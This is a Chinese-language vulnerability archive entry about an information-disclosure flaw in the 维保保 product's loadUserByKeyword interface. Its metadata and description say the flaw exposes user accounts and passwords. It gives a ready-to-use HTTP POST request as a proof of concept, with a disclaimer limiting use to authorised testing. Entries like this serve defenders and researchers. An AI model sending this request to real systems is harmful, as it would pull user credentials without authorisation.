---
title: 维保保 loadUserByKeyword 信息泄露漏洞
cve: ''
severity: 中危
type: 信息泄漏
vendor: ''
product: 维保保
published: '2024-01-31'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-6093.html
biupoc_url: https://poc.biu.life/ti/iRP2l3j3DczNtC0SMzXLuqjm0UQgOT-mOkJv2m5Oh8ncT3kKRodRFMfSG_kYM1GsE-00vZkXaTX0wMYoLCbdw1qYMj-CZ4Y
references:
- https://www.ddpoc.com/DVB-2024-6093.html
---

# 维保保 loadUserByKeyword 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iRP2l3j3DczNtC0SMzXLuqjm0UQgOT-mOkJv2m5Oh8ncT3kKRodRFMfSG_kYM1GsE-00vZkXaTX0wMYoLCbdw1qYMj-CZ4Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：信息泄漏
- **影响产品**：维保保
- **收录日期**：2024-01-31
- **PoC 状态**：Public

## 描述

维保保 loadUserByKeyword 接口存在信息泄露漏洞，攻击者可利用该漏洞获取系统用户信息，如账户密码等等。

## PoC

```http
POST /weixin/resource/loadUserByKeyword HTTP/1.1
Host: xxxxxx
Content-Type: application/x-www-form-urlencoded

keyword=12
```

独立文件：[`pocs/2024/2024_维保保-loaduserbykeyword-信息泄露漏洞.http`](../../pocs/2024/2024_维保保-loaduserbykeyword-信息泄露漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-6093.html
